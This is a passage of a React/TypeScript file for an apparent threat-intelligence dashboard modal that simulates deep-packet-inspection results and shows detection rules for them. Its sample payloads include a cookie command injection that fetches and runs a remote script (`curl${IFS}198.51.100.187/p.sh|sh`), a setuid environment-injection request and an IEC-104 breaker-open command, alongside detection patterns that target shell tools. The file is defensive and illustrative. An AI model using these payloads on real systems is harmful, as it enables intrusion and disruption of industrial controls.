import React, { useEffect, useMemo, useState } from 'react';
import {
  Activity,
  Check,
  Code2,
  Copy,
  FileCode2,
  Layers,
  Lock,
  Radio,
  Shield,
  ShieldAlert,
  Terminal,
  X,
} from 'lucide-react';
import { TelemetryEvent, ThreatIntelIoc } from '../types/security';

export interface Layer7SignatureMatch {
  id: string;
  engine: 'Suricata 7.0' | 'eBPF L7 LSM' | 'Zeek DPI' | 'YARA-Net';
  sid: string;
  name: string;
  protocol: string;
  offsetRange: string;
  severity: 'critical' | 'high' | 'medium';
  matchedToken: string;
  confidencePct: number;
  explanation: string;
}

export interface ParsedDpiPacketProfile {
  sessionId: string;
  l7Protocol: string;
  transportTuple: string;
  alpn: string;
  ja4Fingerprint: string;
  payloadBytes: number;
  shannonEntropy: number;
  inspectionVerdict: 'MALICIOUS_L7_SIGNATURE_MATCH' | 'HIGH_CONFIDENCE_C2_BEACON' | 'ACTIVE_EXPLOIT_PRIMITIVE';
  decodedPayloadAscii: string;
  hexRows: {
    offset: string;
    hexBytes: string[];
    ascii: string;
    highlightStart?: number;
    highlightEnd?: number;
  }[];
  parsedHeaders: { field: string; value: string; anomalyFlag?: string }[];
  signatures: Layer7SignatureMatch[];
  suricataRule: string;
  ebpfFilterSnippet: string;
}

function stringToHexRows(
  rawText: string,
  highlightNeedle?: string
): ParsedDpiPacketProfile['hexRows'] {
  const bytes = Array.from(rawText).map((ch) => ch.charCodeAt(0) & 0xff);
  const needleIdx = highlightNeedle ? rawText.indexOf(highlightNeedle) : -1;
  const needleEnd = needleIdx >= 0 && highlightNeedle ? needleIdx + highlightNeedle.length : -1;
  const rows: ParsedDpiPacketProfile['hexRows'] = [];

  for (let i = 0; i < bytes.length; i += 16) {
    const slice = bytes.slice(i, i + 16);
    const hexBytes = slice.map((b) => b.toString(16).padStart(2, '0'));
    while (hexBytes.length < 16) {
      hexBytes.push('  ');
    }
    const ascii = slice
      .map((b) => (b >= 32 && b <= 126 ? String.fromCharCode(b) : '.'))
      .join('');

    let highlightStart: number | undefined;
    let highlightEnd: number | undefined;
    if (needleIdx >= 0 && needleEnd > i && needleIdx < i + 16) {
      highlightStart = Math.max(0, needleIdx - i);
      highlightEnd = Math.min(slice.length - 1, needleEnd - i - 1);
    }

    rows.push({
      offset: i.toString(16).padStart(4, '0'),
      hexBytes,
      ascii,
      highlightStart,
      highlightEnd,
    });
  }
  return rows;
}

function deterministicHashHex(seed: string, length: number): string {
  let h = 2166136261;
  let out = '';
  for (let round = 0; out.length < length; round++) {
    for (let i = 0; i < seed.length; i++) {
      h ^= seed.charCodeAt(i) + round;
      h = Math.imul(h, 16777619);
    }
    out += (h >>> 0).toString(16).padStart(8, '0');
  }
  return out.slice(0, length);
}

export function buildLayer7DpiProfile(
  ioc: ThreatIntelIoc,
  correlatedEvents: TelemetryEvent[]
): ParsedDpiPacketProfile {
  const firstCve = ioc.cveReferences[0] || 'C2-SIGNATURE';
  const latestEvt = correlatedEvents[0];
  const sessionHash = deterministicHashHex(`${ioc.id}:${ioc.indicatorValue}`, 8).toUpperCase();
  const ja4Prefix = ioc.type === 'Domain' ? 't13d1516h2' : 't13d1714h2';
  const ja4Fingerprint = `${ja4Prefix}_${deterministicHashHex(ioc.indicatorValue, 12)}_${deterministicHashHex(ioc.threatActor, 12)}`;

  const isScada =
    ioc.description.toLowerCase().includes('iec') ||
    ioc.targetSector.toLowerCase().includes('scada') ||
    ioc.targetSector.toLowerCase().includes('sub-station');

  if (ioc.type === 'CVE') {
    if (ioc.indicatorValue === 'CVE-2026-136270') {
      const payload =
        `POST /ci/runner/v1/job-exec HTTP/1.1\r\n` +
        `Host: runner-eu-02.aegiscore.internal\r\n` +
        `X-Job-Env-Override: OUTPUT_CHARSET=UTF-7//TRANSLIT\r\n` +
        `X-Target-Binary: /usr/bin/su (AT_SECURE=1 setuid)\r\n` +
        `Content-Type: application/json\r\n\r\n` +
        `{"env":{"OUTPUT_CHARSET":"ISO-2022-JP//IGNORE","LC_ALL":"en_US.UTF-8"},"cmd":"/usr/bin/passwd --status","cve":"CVE-2026-136270"}`;

      return {
        sessionId: `DPI-L7-${sessionHash}`,
        l7Protocol: 'HTTP/1.1 CI Job Dispatch + eBPF AT_SECURE Exec Correlation',
        transportTuple: latestEvt
          ? `${latestEvt.srcIp}:${latestEvt.srcPort} → ${latestEvt.dstIp}:${latestEvt.dstPort} (TCP)`
          : `10.18.4.55:47210 → 10.24.2.19:8080 (TCP/HTTP)`,
        alpn: 'http/1.1',
        ja4Fingerprint,
        payloadBytes: payload.length,
        shannonEntropy: 5.26,
        inspectionVerdict: 'ACTIVE_EXPLOIT_PRIMITIVE',
        decodedPayloadAscii: payload,
        hexRows: stringToHexRows(payload, 'OUTPUT_CHARSET'),
        parsedHeaders: [
          {
            field: 'Injected Environment Variable',
            value: 'OUTPUT_CHARSET=UTF-7//TRANSLIT (unstripped under AT_SECURE)',
            anomalyFlag: 'glibc 2.2–2.44 Bypass Vector',
          },
          {
            field: 'Target Setuid Prerequisite',
            value: '/usr/bin/su · /usr/bin/passwd (effective UID 0)',
            anomalyFlag: 'Local Privilege Boundary',
          },
          {
            field: 'Advisory & CVSS v3.1',
            value: 'CVE-2026-136270 · 7.8 HIGH (Disclosed 8 Dec 2026 · Not in CISA KEV as of 9 Dec)',
          },
          {
            field: 'Fixed Vendor Revisions',
            value: 'Ubuntu USN-9730-1 (2.39-0ubuntu8.13) · Debian DSA-6693-1 (2.41-12+deb13u6)',
          },
          {
            field: 'Correlated Stream Hits',
            value: `${correlatedEvents.length} live telemetry frames`,
          },
        ],
        signatures: [
          {
            id: `SIG-${sessionHash}-1`,
            engine: 'Suricata 7.0',
            sid: '2091362',
            name: 'AEGISCORE EXPLOIT CVE-2026-136270 OUTPUT_CHARSET Injection in CI Job Payload',
            protocol: 'HTTP/JSON',
            offsetRange: '0x004B–0x0072',
            severity: 'high',
            matchedToken: 'OUTPUT_CHARSET',
            confidencePct: ioc.confidenceScore,
            explanation:
              'Detects CI/runner dispatch or remote shell payloads injecting OUTPUT_CHARSET with non-UTF-8 transliteration targets prior to invoking setuid binaries.',
          },
          {
            id: `SIG-${sessionHash}-2`,
            engine: 'eBPF L7 LSM',
            sid: 'EBPF-ATSEC-136',
            name: 'AT_SECURE Setuid Execution Retaining Caller OUTPUT_CHARSET',
            protocol: 'execve() -> dcigettext()',
            offsetRange: '0x00AE–0x00D4',
            severity: 'high',
            matchedToken: 'AT_SECURE=1 setuid',
            confidencePct: 96,
            explanation:
              'Correlates Linux kernel AT_SECURE=1 transitions on unpatched glibc 2.2–2.44 hosts where OUTPUT_CHARSET survives dynamic-linker scrubbing.',
          },
        ],
        suricataRule: `alert http $HOME_NET any -> $CI_RUNNERS any (msg:"AEGISCORE ATTEMPT CVE-2026-136270 glibc OUTPUT_CHARSET Setuid Abuse"; flow:established,to_server; http.request_body; content:"OUTPUT_CHARSET"; nocase; reference:cve,CVE-2026-136270; classtype:attempted-user; sid:2091362; rev:1;)`,
        ebpfFilterSnippet: `# Verify exact libc6 package revision & isolate CI runners without setuid binaries\ndpkg-query -W -f='\${Package} \${Version}\\n' libc6\n# Enforce allowPrivilegeEscalation: false (PR_SET_NO_NEW_PRIVS) on CI pods`,
      };
    }

    const uri =
      ioc.indicatorValue === 'CVE-2024-3400'
        ? '/ssl-vpn/hipreport.esp'
        : `/api/v1/gateway/auth?exploit=${ioc.indicatorValue}`;
    const payload =
      `POST ${uri} HTTP/1.1\r\n` +
      `Host: gw-edge-eu-01.aegiscore.internal\r\n` +
      `User-Agent: Mozilla/5.0 (compatible; AegisProbe)\r\n` +
      `Cookie: SESSID=/../../../opt/panlogs/tmp/device_telemetry/minute/cmd\`curl\${IFS}198.51.100.187/p.sh|sh\`\r\n` +
      `Content-Type: application/x-www-form-urlencoded\r\n` +
      `Content-Length: 148\r\n\r\n` +
      `telemetry_tag=${ioc.indicatorValue}&exec_stage=preauth_rce`;

    return {
      sessionId: `DPI-L7-${sessionHash}`,
      l7Protocol: 'HTTPS / HTTP/1.1 (TLS-Decrypted Edge Mirror)',
      transportTuple: latestEvt
        ? `${latestEvt.srcIp}:${latestEvt.srcPort} → ${latestEvt.dstIp}:${latestEvt.dstPort} (TCP)`
        : `0.0.0.0:49182 → 10.24.0.10:443 (TCP/TLS)`,
      alpn: 'http/1.1',
      ja4Fingerprint,
      payloadBytes: payload.length,
      shannonEntropy: 5.42,
      inspectionVerdict: 'ACTIVE_EXPLOIT_PRIMITIVE',
      decodedPayloadAscii: payload,
      hexRows: stringToHexRows(payload, 'SESSID=/../../../'),
      parsedHeaders: [
        { field: 'HTTP Request-Line', value: `POST ${uri} HTTP/1.1`, anomalyFlag: 'Exploit Target URI' },
        { field: 'Cookie Header', value: 'SESSID=/../../../opt/panlogs/tmp/...`curl${IFS}...`', anomalyFlag: 'Path Traversal + Command Injection' },
        { field: 'CVE Advisory Reference', value: ioc.indicatorValue, anomalyFlag: 'CISA KEV Active Exploit' },
        { field: 'TLS ALPN / Cipher', value: 'http/1.1 · TLS_AES_256_GCM_SHA384' },
        { field: 'Correlated Stream Hits', value: `${correlatedEvents.length} live telemetry frames` },
      ],
      signatures: [
        {
          id: `SIG-${sessionHash}-1`,
          engine: 'Suricata 7.0',
          sid: '2052184',
          name: `ET EXPLOIT ${ioc.indicatorValue} Pre-Auth Command Injection in Cookie`,
          protocol: 'HTTP/TLS',
          offsetRange: '0x0074–0x00BF',
          severity: 'critical',
          matchedToken: 'SESSID=/../../../',
          confidencePct: ioc.confidenceScore,
          explanation:
            'Detects directory traversal combined with POSIX ${IFS} shell metacharacter injection inside perimeter SSL-VPN session cookie headers.',
        },
        {
          id: `SIG-${sessionHash}-2`,
          engine: 'eBPF L7 LSM',
          sid: 'EBPF-L7-904',
          name: 'Unauthenticated Shell Subprocess Spawn After SSL-VPN POST',
          protocol: 'HTTP -> execve()',
          offsetRange: '0x00A1–0x00C8',
          severity: 'critical',
          matchedToken: 'curl${IFS}',
          confidencePct: 97,
          explanation:
            'Correlates L7 reverse-proxy URI parse with kernel eBPF execve tracepoint attempting outbound staging fetch.',
        },
      ],
      suricataRule: `alert http $EXTERNAL_NET any -> $HOME_NET 443 (msg:"AEGISCORE EXPLOIT ${ioc.indicatorValue} L7 Command Injection"; flow:established,to_server; http.method; content:"POST"; http.cookie; content:"SESSID=/../../../"; fast_pattern; classtype:attempted-admin; reference:cve,${ioc.indicatorValue}; sid:2052184; rev:3;)`,
      ebpfFilterSnippet: `// Cilium Tetragon / eBPF L7 HTTP Policy\nmatchArgs: [{ index: 0, operator: "Prefix", values: ["/bin/sh", "/usr/bin/curl"] }]\nl7Parser: "http" -> drop_on_cookie_regex("SESSID=\\.\\./\\.\\./")`,
    };
  }

  if (ioc.type === 'SHA-256') {
    const shortHash = ioc.indicatorValue.slice(0, 24);
    const payload =
      `\x7fELF\x02\x01\x01\x00\x00\x00\x00\x00\x00\x00\x00\x00` +
      `POST /v2/datastore/sync HTTP/2\r\n` +
      `X-Artifact-Digest: sha256:${shortHash}\r\n` +
      `X-Encryptor-Stage: LOCKBIT_ELF_X64\r\n` +
      `Content-Type: application/octet-stream\r\n\r\n` +
      `MAGIC=0x7F454C46;KEY_EXCH=CURVE25519;TARGET=/vmfs/volumes/esxi-core`;

    return {
      sessionId: `DPI-L7-${sessionHash}`,
      l7Protocol: 'HTTP/2 Binary Stream + SMB3 Payload Extraction',
      transportTuple: latestEvt
        ? `${latestEvt.srcIp}:${latestEvt.srcPort} → ${latestEvt.dstIp}:${latestEvt.dstPort} (TCP)`
        : `185.190.141.2:443 → 10.40.12.8:51844 (TCP/HTTP2)`,
      alpn: 'h2',
      ja4Fingerprint,
      payloadBytes: payload.length,
      shannonEntropy: 7.84,
      inspectionVerdict: 'MALICIOUS_L7_SIGNATURE_MATCH',
      decodedPayloadAscii: payload,
      hexRows: stringToHexRows(payload, 'LOCKBIT_ELF_X64'),
      parsedHeaders: [
        { field: 'Extracted File Magic', value: '0x7F 45 4C 46 (ELF 64-bit LSB executable)', anomalyFlag: 'Unsigned Binary Over Wire' },
        { field: 'SHA-256 Stream Digest', value: ioc.indicatorValue, anomalyFlag: 'MISP CIRCL Exact Match' },
        { field: 'Shannon Entropy', value: '7.84 bits/byte (Packed / Encrypted)', anomalyFlag: 'High Entropy > 7.5' },
        { field: 'HTTP/2 Pseudo-Headers', value: ':method POST · :path /v2/datastore/sync' },
        { field: 'Correlated Stream Hits', value: `${correlatedEvents.length} live telemetry frames` },
      ],
      signatures: [
        {
          id: `SIG-${sessionHash}-1`,
          engine: 'YARA-Net',
          sid: 'YARA-ELF-7721',
          name: 'ELF64 Ransomware Hypervisor Encryptor Wire Carve',
          protocol: 'HTTP/2 / SMB3',
          offsetRange: '0x0000–0x000F',
          severity: 'critical',
          matchedToken: '7F 45 4C 46',
          confidencePct: ioc.confidenceScore,
          explanation:
            'Inline DPI stream reassembly carved an unsigned ELF64 binary matching known ransomware payload hash and hypervisor volume targeting strings.',
        },
        {
          id: `SIG-${sessionHash}-2`,
          engine: 'Zeek DPI',
          sid: 'ZEEK-FILE-410',
          name: 'High-Entropy Octet-Stream Artifact Transfer',
          protocol: 'HTTP/2',
          offsetRange: '0x0052–0x0078',
          severity: 'high',
          matchedToken: 'LOCKBIT_ELF_X64',
          confidencePct: 95,
          explanation:
            'Stream entropy exceeds 7.8 bits/byte combined with anomalous datastore sync path targeting virtualization storage.',
        },
      ],
      suricataRule: `alert http any any -> $HOME_NET any (msg:"AEGISCORE MALWARE SHA-256 ELF Ransomware Transfer"; flow:established,to_client; filesha256:aegiscore_deny_hashes.sha256; content:"|7f 45 4c 46|"; depth:4; classtype:trojan-activity; sid:2097721; rev:1;)`,
      ebpfFilterSnippet: `// OpenBSD PF + eBPF LSM Binary Digest Gate\nblock_sha256("${ioc.indicatorValue.slice(0, 32)}...")\naction: SIGKILL + QUARANTINE_VLAN_999`,
    };
  }

  if (ioc.type === 'Domain') {
    const cleanDomain = ioc.indicatorValue.replace(/\[\.\]/g, '.');
    const payload =
      `GET /dns-query?name=7a9f2c.${cleanDomain}&type=TXT HTTP/2\r\n` +
      `Host: ${cleanDomain}\r\n` +
      `Accept: application/dns-message\r\n` +
      `TLS-SNI: ${cleanDomain}\r\n` +
      `X-Beacon-Nonce: 4d8f12e9a01c3b77\r\n\r\n` +
      `TXT_RESP="v=sync1;cmd=c2_poll;sleep=45;jitter=18"`;

    return {
      sessionId: `DPI-L7-${sessionHash}`,
      l7Protocol: 'DNS-over-HTTPS (DoH / RFC 8484) + TLS 1.3 SNI',
      transportTuple: latestEvt
        ? `${latestEvt.srcIp}:${latestEvt.srcPort} → ${latestEvt.dstIp}:${latestEvt.dstPort} (TCP)`
        : `10.12.4.19:53412 → 198.51.100.44:443 (TCP/DoH)`,
      alpn: 'h2',
      ja4Fingerprint,
      payloadBytes: payload.length,
      shannonEntropy: 6.18,
      inspectionVerdict: 'HIGH_CONFIDENCE_C2_BEACON',
      decodedPayloadAscii: payload,
      hexRows: stringToHexRows(payload, cleanDomain),
      parsedHeaders: [
        { field: 'TLS ClientHello SNI', value: cleanDomain, anomalyFlag: 'Watchlisted C2 Domain' },
        { field: 'DoH Query Path', value: `/dns-query?name=7a9f2c.${cleanDomain}&type=TXT`, anomalyFlag: 'Hex-Encoded Subdomain Exfil' },
        { field: 'HTTP Accept Header', value: 'application/dns-message (RFC 8484)' },
        { field: 'Beacon Cadence', value: '45s interval · 18% jitter (periodic)', anomalyFlag: 'Automated C2 Polling' },
        { field: 'Correlated Stream Hits', value: `${correlatedEvents.length} live telemetry frames` },
      ],
      signatures: [
        {
          id: `SIG-${sessionHash}-1`,
          engine: 'Suricata 7.0',
          sid: '2048912',
          name: `ET HUNTING DoH TXT C2 Beaconing to ${cleanDomain}`,
          protocol: 'TLS/DoH',
          offsetRange: '0x0015–0x0049',
          severity: ioc.severity === 'low' ? 'medium' : ioc.severity,
          matchedToken: cleanDomain,
          confidencePct: ioc.confidenceScore,
          explanation:
            'Matches TLS ClientHello SNI and RFC 8484 DNS-over-HTTPS TXT query structure used to smuggle C2 tasking past traditional UDP/53 resolvers.',
        },
        {
          id: `SIG-${sessionHash}-2`,
          engine: 'Zeek DPI',
          sid: 'ZEEK-DNS-308',
          name: 'High-Entropy Hex Label Subdomain Prefix Detected',
          protocol: 'DNS/HTTP2',
          offsetRange: '0x000F–0x0024',
          severity: 'high',
          matchedToken: '7a9f2c.',
          confidencePct: 91,
          explanation:
            'Leading hexadecimal subdomain token exhibits algorithmic DGA/session-ID structure correlated with beacon jitter.',
        },
      ],
      suricataRule: `alert tls $HOME_NET any -> $EXTERNAL_NET 443 (msg:"AEGISCORE C2 TLS SNI ${cleanDomain}"; tls.sni; content:"${cleanDomain}"; nocase; endswith; classtype:trojan-activity; sid:2048912; rev:2;)`,
      ebpfFilterSnippet: `// NFTables + Unbound RPZ Sinkhole Rule\nlocal-zone: "${cleanDomain}." always_nxdomain\n# Drop DoH egress to non-approved resolvers`,
    };
  }

  if (isScada) {
    const payload =
      `\x68\x0e\x04\x00\x02\x00\x2d\x01\x06\x00\x01\x00\x00\x10\x00\x81` +
      `IEC60870-5-104 APDU TYPE=45 (C_SC_NA_1) CAUSE=ACT ` +
      `SRC=${ioc.indicatorValue} IOA=0x001000 CMD=BREAKER_OPEN_OVERRIDE`;

    return {
      sessionId: `DPI-L7-${sessionHash}`,
      l7Protocol: 'IEC 60870-5-104 (OT SCADA Telecontrol)',
      transportTuple: latestEvt
        ? `${latestEvt.srcIp}:${latestEvt.srcPort} → ${latestEvt.dstIp}:${latestEvt.dstPort} (TCP)`
        : `${ioc.indicatorValue}:51204 → 10.99.2.14:2404 (TCP/IEC104)`,
      alpn: 'none (cleartext OT)',
      ja4Fingerprint: 'ot_iec104_unencrypted_apdu45',
      payloadBytes: payload.length,
      shannonEntropy: 4.88,
      inspectionVerdict: 'ACTIVE_EXPLOIT_PRIMITIVE',
      decodedPayloadAscii: payload,
      hexRows: stringToHexRows(payload, 'C_SC_NA_1'),
      parsedHeaders: [
        { field: 'IEC-104 Start Byte / APCI', value: '0x68 · Length 14 · I-Frame (Tx:2 / Rx:1)', anomalyFlag: 'Unauthorized Remote Origin' },
        { field: 'ASDU Type ID', value: 'Type 45 (C_SC_NA_1 — Single Command)', anomalyFlag: 'Breaker State Modification' },
        { field: 'Cause of Transmission', value: '0x06 (Activation)', anomalyFlag: 'Safety Interlock Violation' },
        { field: 'Source Threat Node', value: `${ioc.indicatorValue} (${ioc.geolocation?.asn || 'External ASN'})` },
        { field: 'Correlated Stream Hits', value: `${correlatedEvents.length} live telemetry frames` },
      ],
      signatures: [
        {
          id: `SIG-${sessionHash}-1`,
          engine: 'Suricata 7.0',
          sid: '2061104',
          name: 'AEGISCORE OT SCADA Unauthorized IEC-104 Single Command (Type 45)',
          protocol: 'IEC-104',
          offsetRange: '0x0000–0x0010',
          severity: 'critical',
          matchedToken: '68 0E .. 2D 01 06',
          confidencePct: ioc.confidenceScore,
          explanation:
            'Detects an external/non-HMI source issuing an IEC 60870-5-104 Type 45 activation command targeting Purdue Level 1 substation RTUs.',
        },
        {
          id: `SIG-${sessionHash}-2`,
          engine: 'eBPF L7 LSM',
          sid: 'EBPF-OT-104',
          name: 'Purdue Zone Boundary Violation on TCP/2404',
          protocol: 'TCP/2404',
          offsetRange: '0x0034–0x0052',
          severity: 'critical',
          matchedToken: 'BREAKER_OPEN_OVERRIDE',
          confidencePct: 99,
          explanation:
            'Blocks telecontrol command injection across IT/OT diode boundary and trips immediate OpenBSD PF table isolation.',
        },
      ],
      suricataRule: `alert tcp ${ioc.indicatorValue} any -> $SCADA_RTU_NET 2404 (msg:"AEGISCORE OT MALICIOUS IEC-104 ASDU Type 45 Override"; flow:established,to_server; content:"|68|"; depth:1; content:"|2d 01 06|"; offset:6; depth:3; classtype:attempted-dos; sid:2061104; rev:1;)`,
      ebpfFilterSnippet: `# OpenBSD PF OT Diode Hard Isolation\nblock drop in quick on vlan204 proto tcp from ${ioc.indicatorValue} to <scada_rtus> port 2404`,
    };
  }

  // Default IPv4 / CIDR C2 TLS & HTTP/2 beacon signature dissection
  const c2Port = latestEvt?.dstPort || 8443;
  const payload =
    `POST /api/v3/telemetry/heartbeat HTTP/1.1\r\n` +
    `Host: ${ioc.indicatorValue}:${c2Port}\r\n` +
    `User-Agent: Go-http-client/2.0\r\n` +
    `X-C2-Profile: ${ioc.feedSource.replace(/\s+/g, '_')}\r\n` +
    `X-MITRE-Vector: ${firstCve}\r\n` +
    `Content-Type: application/octet-stream\r\n\r\n` +
    `BEACON_ID=${sessionHash};ACTOR=${ioc.threatActor.slice(0, 18)};TLS_JA4=${ja4Fingerprint.slice(0, 18)}`;

  return {
    sessionId: `DPI-L7-${sessionHash}`,
    l7Protocol: `TLS 1.3 + Encrypted C2 HTTP Tunnel (TCP/${c2Port})`,
    transportTuple: latestEvt
      ? `${latestEvt.srcIp}:${latestEvt.srcPort} → ${latestEvt.dstIp}:${latestEvt.dstPort} (${latestEvt.proto})`
      : `10.14.8.22:54810 → ${ioc.indicatorValue}:${c2Port} (TCP/TLS)`,
    alpn: 'h2 / http/1.1',
    ja4Fingerprint,
    payloadBytes: payload.length,
    shannonEntropy: 6.92,
    inspectionVerdict:
      ioc.severity === 'critical' ? 'MALICIOUS_L7_SIGNATURE_MATCH' : 'HIGH_CONFIDENCE_C2_BEACON',
    decodedPayloadAscii: payload,
    hexRows: stringToHexRows(payload, `BEACON_ID=${sessionHash}`),
    parsedHeaders: [
      { field: 'TLS JA4 Fingerprint', value: ja4Fingerprint, anomalyFlag: 'Matches Known C2 Implant' },
      { field: 'HTTP Host / Endpoint', value: `${ioc.indicatorValue}:${c2Port} · /api/v3/telemetry/heartbeat`, anomalyFlag: 'Direct IP Host Header' },
      { field: 'User-Agent Signature', value: 'Go-http-client/2.0 (Non-Browser Automation)', anomalyFlag: 'Suspicious Implant UA' },
      { field: 'MITRE / CVE Correlation', value: `${ioc.mitreTactic} (${firstCve})` },
      { field: 'Correlated Stream Hits', value: `${correlatedEvents.length} live telemetry frames` },
    ],
    signatures: [
      {
        id: `SIG-${sessionHash}-1`,
        engine: 'Suricata 7.0',
        sid: `208${sessionHash.slice(0, 4).replace(/[^0-9]/g, '4').padEnd(4, '7')}`,
        name: `ET MALWARE ${ioc.feedSource} C2 Heartbeat to Direct IP (${ioc.indicatorValue})`,
        protocol: 'HTTP/TLS',
        offsetRange: '0x002A–0x0054',
        severity: ioc.severity === 'low' ? 'medium' : ioc.severity,
        matchedToken: `Host: ${ioc.indicatorValue}`,
        confidencePct: ioc.confidenceScore,
        explanation:
          'Direct IPv4/CIDR HTTP Host header paired with non-standard port TLS handshake and periodic fixed-size binary heartbeat payload.',
      },
      {
        id: `SIG-${sessionHash}-2`,
        engine: 'eBPF L7 LSM',
        sid: 'EBPF-TLS-519',
        name: 'Anomalous JA4 TLS ClientHello + Periodic Beacon Cadence',
        protocol: 'TLS 1.3',
        offsetRange: '0x0098–0x00C2',
        severity: ioc.severity === 'critical' ? 'critical' : 'high',
        matchedToken: `BEACON_ID=${sessionHash}`,
        confidencePct: Math.max(82, ioc.confidenceScore - 2),
        explanation:
          'Kernel socket filter observed repeated encrypted POST beacons matching known threat actor TLS cipher ordering and payload entropy.',
      },
    ],
    suricataRule: `alert tcp $HOME_NET any -> ${ioc.indicatorValue} ${c2Port} (msg:"AEGISCORE CTI L7 C2 Beacon ${ioc.indicatorValue} (${ioc.feedSource})"; flow:established,to_server; content:"POST /api/v3/telemetry/heartbeat"; http_uri; classtype:trojan-activity; sid:2084419; rev:1;)`,
    ebpfFilterSnippet: `# OpenBSD PF + Linux nftables Synchronized Drop\npfctl -t <aegis_global_deny> -T add ${ioc.indicatorValue}\nnft add element inet aegiscore global_deny { ${ioc.indicatorValue} }`,
  };
}

interface ThreatIntelDpiModalProps {
  ioc: ThreatIntelIoc;
  correlatedEvents: TelemetryEvent[];
  isDenied: boolean;
  onClose: () => void;
  onBlockIndicator?: (ioc: ThreatIntelIoc) => void;
}

export const ThreatIntelDpiModal: React.FC<ThreatIntelDpiModalProps> = ({
  ioc,
  correlatedEvents,
  isDenied,
  onClose,
  onBlockIndicator,
}) => {
  const [activeTab, setActiveTab] = useState<'payload' | 'headers' | 'rules'>('payload');
  const [selectedSigIdx, setSelectedSigIdx] = useState<number>(0);
  const [copiedRule, setCopiedRule] = useState<'suricata' | 'ebpf' | null>(null);

  const profile = useMemo(
    () => buildLayer7DpiProfile(ioc, correlatedEvents),
    [ioc, correlatedEvents]
  );

  useEffect(() => {
    const onKeyDown = (e: KeyboardEvent) => {
      if (e.key === 'Escape') {
        onClose();
      }
    };
    window.addEventListener('keydown', onKeyDown);
    return () => window.removeEventListener('keydown', onKeyDown);
  }, [onClose]);

  const handleCopy = (text: string, kind: 'suricata' | 'ebpf') => {
    navigator.clipboard.writeText(text);
    setCopiedRule(kind);
    setTimeout(() => setCopiedRule(null), 2000);
  };

  const activeSig = profile.signatures[selectedSigIdx] || profile.signatures[0];
  const isCritical = ioc.severity === 'critical';

  return (
    <div
      className="fixed inset-0 z-50 flex items-center justify-center p-4 bg-black/80 backdrop-blur-sm"
      role="dialog"
      aria-modal="true"
      aria-labelledby="dpi-modal-title"
      onClick={onClose}
    >
      <div
        className="bg-slate-900 border border-slate-700 rounded-2xl w-full max-w-4xl max-h-[90vh] overflow-y-auto shadow-2xl p-5 sm:p-6 space-y-5 text-slate-200"
        onClick={(e) => e.stopPropagation()}
      >
        {/* Modal Header */}
        <div className="flex items-start justify-between gap-4 pb-3.5 border-b border-slate-800">
          <div className="flex items-start gap-3">
            <div
              className={`p-2.5 rounded-xl border shrink-0 ${
                isCritical
                  ? 'bg-rose-950/80 border-rose-800 text-rose-400'
                  : 'bg-cyan-950/80 border-cyan-800 text-cyan-400'
              }`}
            >
              <Terminal className="w-5 h-5" />
            </div>
            <div>
              <div className="flex flex-wrap items-center gap-2">
                <h3 id="dpi-modal-title" className="text-base font-bold text-slate-100">
                  Layer 7 Deep-Packet Inspection (DPI) Signature Analyzer
                </h3>
                <span className="px-2 py-0.5 rounded text-[10px] font-mono font-bold bg-cyan-950 text-cyan-300 border border-cyan-800">
                  {profile.sessionId}
                </span>
                <span
                  className={`px-2 py-0.5 rounded text-[10px] font-mono font-bold uppercase ${
                    isCritical
                      ? 'bg-rose-950 text-rose-300 border border-rose-800'
                      : ioc.severity === 'high'
                        ? 'bg-amber-950 text-amber-300 border border-amber-800'
                        : 'bg-slate-800 text-slate-300 border border-slate-700'
                  }`}
                >
                  {ioc.severity} · {ioc.type}
                </span>
              </div>
              <p className="text-xs text-slate-400 mt-1 font-mono break-all">
                Indicator:{' '}
                <span className="text-cyan-300 font-semibold">{ioc.indicatorValue}</span> ·{' '}
                <span className="text-slate-300 font-sans">{ioc.threatActor}</span>
              </p>
            </div>
          </div>

          <button
            type="button"
            onClick={onClose}
            aria-label="Close Deep-Packet Inspection modal"
            className="p-1.5 rounded-lg text-slate-400 hover:text-slate-100 hover:bg-slate-800 transition-colors cursor-pointer"
          >
            <X className="w-5 h-5" />
          </button>
        </div>

        {/* L7 Dissector Summary Metrics */}
        <div className="grid grid-cols-1 sm:grid-cols-2 lg:grid-cols-4 gap-3 text-xs font-mono">
          <div className="bg-slate-950 border border-slate-800 rounded-xl p-3">
            <span className="text-[10px] text-slate-500 uppercase block">Detected L7 Protocol</span>
            <span className="text-cyan-300 font-semibold mt-1 block leading-snug">
              {profile.l7Protocol}
            </span>
          </div>
          <div className="bg-slate-950 border border-slate-800 rounded-xl p-3">
            <span className="text-[10px] text-slate-500 uppercase block">TLS JA4 Fingerprint</span>
            <span className="text-slate-200 font-semibold mt-1 block truncate" title={profile.ja4Fingerprint}>
              {profile.ja4Fingerprint}
            </span>
          </div>
          <div className="bg-slate-950 border border-slate-800 rounded-xl p-3">
            <span className="text-[10px] text-slate-500 uppercase block">Payload Size / Entropy</span>
            <span className="text-amber-300 font-semibold mt-1 block tabular-nums">
              {profile.payloadBytes} B · {profile.shannonEntropy.toFixed(2)} bits/B
            </span>
          </div>
          <div className="bg-slate-950 border border-slate-800 rounded-xl p-3">
            <span className="text-[10px] text-slate-500 uppercase block">DPI Verdict</span>
            <span className="text-rose-400 font-bold mt-1 block truncate">
              {profile.inspectionVerdict}
            </span>
          </div>
        </div>

        {/* Matched Layer 7 Signatures Selector */}
        <div className="space-y-2">
          <div className="flex items-center justify-between">
            <h4 className="text-xs font-mono font-bold uppercase tracking-wider text-slate-300 flex items-center gap-1.5">
              <ShieldAlert className="w-3.5 h-3.5 text-rose-400" />
              Parsed Layer 7 Payload Signatures ({profile.signatures.length})
            </h4>
            <span className="text-[11px] font-mono text-slate-400">
              Flow: {profile.transportTuple}
            </span>
          </div>

          <div className="grid grid-cols-1 md:grid-cols-2 gap-2.5">
            {profile.signatures.map((sig, idx) => {
              const selected = idx === selectedSigIdx;
              return (
                <button
                  key={sig.id}
                  type="button"
                  onClick={() => setSelectedSigIdx(idx)}
                  className={`text-left p-3 rounded-xl border transition-colors cursor-pointer ${
                    selected
                      ? 'bg-slate-950 border-cyan-600/80 ring-1 ring-cyan-500/30'
                      : 'bg-slate-950/60 border-slate-800 hover:border-slate-700'
                  }`}
                >
                  <div className="flex items-center justify-between gap-2 text-[10px] font-mono">
                    <span className="text-cyan-400 font-semibold">
                      {sig.engine} · SID {sig.sid}
                    </span>
                    <span className="text-slate-400 tabular-nums">
                      Offset {sig.offsetRange} · {sig.confidencePct}%
                    </span>
                  </div>
                  <div className="text-xs font-semibold text-slate-100 mt-1">{sig.name}</div>
                  <div className="mt-1.5 flex items-center gap-2 text-[11px] font-mono">
